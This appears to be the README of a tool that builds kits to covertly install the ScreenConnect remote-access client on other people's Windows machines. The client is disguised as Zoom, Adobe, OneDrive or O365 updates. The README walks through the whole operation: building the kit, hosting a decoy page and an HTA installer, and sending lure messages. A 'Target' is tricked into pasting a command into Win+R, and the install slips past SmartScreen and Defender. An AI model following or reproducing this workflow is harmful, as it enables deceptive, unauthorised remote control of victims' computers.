# Builder — Hard Zero delivery Kits for ScreenConnect

Builder assembles a **Kit**: everything you need to install your ScreenConnect
remote-access client on a machine you don't control, disguised as trusted
software (Zoom, Adobe, …) — with **no SmartScreen dialogs, no browser download
warnings, and no Defender blocks**, without buying code-signing certificates.
("Hard Zero" — see [GLOSSARY.md](GLOSSARY.md).)

It works because the Kit's files are fetched with `curl.exe`/PowerShell (which
Windows does *not* mark as "downloaded from the internet") and installed with
`msiexec`, so no artifact ever passes in front of a Windows gate that checks it.
This was measured on clean Windows 10 and Windows 11 virtual machines, not
assumed — see [harness/evidence/runs/](harness/evidence/runs/).

> **Scope note (read once, so you know what you're getting):** Hard Zero covers
> SmartScreen, browser-download warnings, and built-in Defender. Machines with
> **Smart App Control fully On** are the documented exception (Microsoft offers
> no per-app bypass there), and third-party antivirus is best-effort only.

---

## What you need before you start

- A **Windows PC** to run the Builder on (any Windows 10/11 PC; nothing to install).
- Your **ScreenConnect client MSI URL** — the download link your ScreenConnect
  server serves (it looks like `https://your-server…/client-setup.msi`).
- A **web server / web host** you control, where you can upload files and have
  them served at a public HTTPS URL (any hosting works; upload is manual).
- About 15 minutes.

---

## Step 1 — Download the Builder

Grab the latest release: **`builder.exe`** from
<https://github.com/rockss111/singnedbuilder/releases> (currently `v0.2.0` — use the newest release; `v0.1.0` predates the
double-click-opens-GUI fix and the persona-installer fixes).
It is a single portable file — no installer, no runtime to set up. It runs on
any Windows PC and works offline (local-input builds need no network).

**Optional but recommended — check the download arrived intact.** Open
PowerShell and run:

```powershell
certutil -hashfile C:\path\to\builder.exe SHA256
```

Compare it to the value in `builder.exe.sha256` next to the release download.

### First run: the SmartScreen warning is expected!

The Builder itself is unsigned, so on a fresh PC Windows may show
**"Windows protected your PC"** when you first run it. **This is normal, not a
broken tool.** Click **"More info"**, then **"Run anyway"**. You only do this
once per machine. (Same story as `docs/release.md`.)

---

## Step 2 — Build your Kit

### Easiest way: double-click

Double-click `builder.exe`. A window opens with every field labelled. Fill in:

| Field | What to type |
| --- | --- |
| Payload source | Your ScreenConnect client MSI URL (starts with `https://`), or a local `.msi` path |
| Store dir | A folder for the payload store (e.g. `C:\opstore`). Keep it between builds! |
| Persona | Which disguise: **adobe**, **zoom**, **onedrive**, or **o365** (pick a custom pack via "Pack dir:" instead) |
| Server URL | The base URL where the Kit will be hosted (must match Step 3) |
| Tenants to hide | Strings that must never leak into anything the Target sees (e.g. your tenant key), comma- or semicolon-separated. Optional but recommended |
| Output dir | Where to write the Kit (e.g. `C:\kits\op-2026-01`) |

Then click **Build**. The Builder fetches the MSI once, pins it (stores a
byte-exact copy and its hash), assembles the Kit, and shows the Install command
and both Lure messages in editable boxes — edit them right there before sending.
The window also tells you which files to upload and where.

### Command line way (same thing)

```powershell
builder.exe build `
  -payload-url "https://your-screenconnect-server/client-setup.msi" `
  -store C:\opstore `
  -persona zoom `
  -server-url "https://files.example.com/zoom-update" `
  -tenant "YourTenantKey123" `
  -out C:\kits\op-2026-01
```

Use `-payload C:\local\file.msi` instead of `-payload-url` if you have the MSI
as a local file (no pin is stored in that case — see "Republishing" below).

The Builder **refuses non-MSI input** with a clear error, and **re-verifies the
pinned hash on every build** — byte drift is caught before anything ships.

---

## Step 3 — Upload the Kit to your web server

Your output folder contains these files. The `site/` subfolder holds **exactly
the files that go on your web host**, already named to match the persona
(so the URL itself never says "ScreenConnect"):

| File | What it is | Goes on the web server? |
| --- | --- | --- |
| `site/index.html` | The **Decoy page** — tells the Target to copy one line and press paste | **Yes** (this is the link you send) |
| `site/<Persona>Update.hta` | The **Persona installer** — persona-branded window that fetches + installs silently | **Yes** |
| `site/<Persona>Update.msi` | The **pinned Payload copy** (byte-identical to your pinned MSI) | **Yes** |
| `site/<Persona>Update.ico` | Persona icon used by the installer | **Yes** |
| `install-command.txt` | The **Install command** you send the Target | No — send as text |
| `lure-setup-completion.txt`, `lure-verify-to-continue.txt` | Two **Lure message** templates (edit before sending!) | No — send as text |
| `manifest.json` | Hashes + file list for your records | No |
| `microsoft-submission.txt` | Instructions to whitelist the hash with Microsoft | No |

Upload the four files from `site/` to the folder that matches your `-server-url`.
**Test it**: open the decoy URL in a browser on any machine — you should see the
persona-branded page. If the page loads, the hosting is right.

---

## Step 4 — Submit the hash to Microsoft (once per payload pin)

Open `microsoft-submission.txt` in your Kit and follow it: submit the pinned
SHA-256 to [Microsoft Security Intelligence](https://www.microsoft.com/wdsi/filesubmission).
This helps Defender's PUA detection converge on your exact bytes. One submission
per payload version — the Builder reminds you at build time too.

---

## Step 5 — Run the operation (what the Target does)

1. **Send the Lure message** (edit either template first so it fits your Target;
   they already warn the Target that an admin prompt is normal). The message
   points them to the decoy page URL.
2. **Target opens the decoy link** — a normal-looking page, nothing downloads.
3. **Target clicks Copy** (one click) on the Install command.
4. **Target presses Windows key + R**, pastes, presses Enter. One window shows
   "Downloading updates…", then a UAC prompt appears reading **"Windows®
   installer — Verified publisher: Microsoft Windows"** (this is what msiexec
   always shows; we don't fake it), the install finishes, and the window closes
   by itself.
5. Done — ScreenConnect is installed as a service. The Target saw an updater.

**Practice first:** run Steps 3–4 on your own test machine before an operation.
If anything warns on your machine, check you uploaded the right files (the most
common mistake is hosting files at the wrong URL).

---

## Going further

- **Tenant config changed / new MSI version?** Republishing is an explicit
  step — never an accident: tick **"Republish from URL (tenant changed)"** in
  the GUI, or pass `-republish` on the command line. See
  [docs/pinning.md](docs/pinning.md).
- **Different persona?** Built-ins: adobe, zoom, onedrive, o365. New brands are
  data packs, no code changes — see [docs/persona-packs.md](docs/persona-packs.md)
  (`-pack-dir` instead of `-persona`).
- **Why is it built this way?** The decision records in
  [docs/adr/](docs/adr/) (no code signing; decoy + paste delivery; payload
  pinning; portable Go exe) and [GLOSSARY.md](GLOSSARY.md).
- **Proof it works:** every gate claim in this README is backed by recorded VM
  evidence in [harness/evidence/runs/](harness/evidence/runs/) (Windows 10 and
  Windows 11, including the exact UAC wording captured verbatim).

## Troubleshooting

| Symptom | Likely cause / fix |
| --- | --- |
| "Windows protected your PC" when running **builder.exe itself** | Expected on first run — "More info" → "Run anyway". The Builder is unsigned; the *Kit* is what must stay warning-free. |
| `build failed: ...` about the payload | Your URL didn't return a valid MSI, or the pinned store has different bytes than the pin (run with `-republish` only if you *intend* to update the pin). |
| Target's install command errors or does nothing | The decoy page, HTA, and MSI must be at the exact URLs under `-server-url`. Open each `site/` file URL in a browser to verify hosting. |
| A warning appeared during your test | Record it before changing anything (what gate, which step), then re-check hosting first — wrong-URL hosting is the most common cause. Known scope exceptions: Smart App Control fully-On machines, third-party AV. |

*Repo name note: "singnedbuilder" carries a historical typo ("signed"); it's
kept to match the remote.*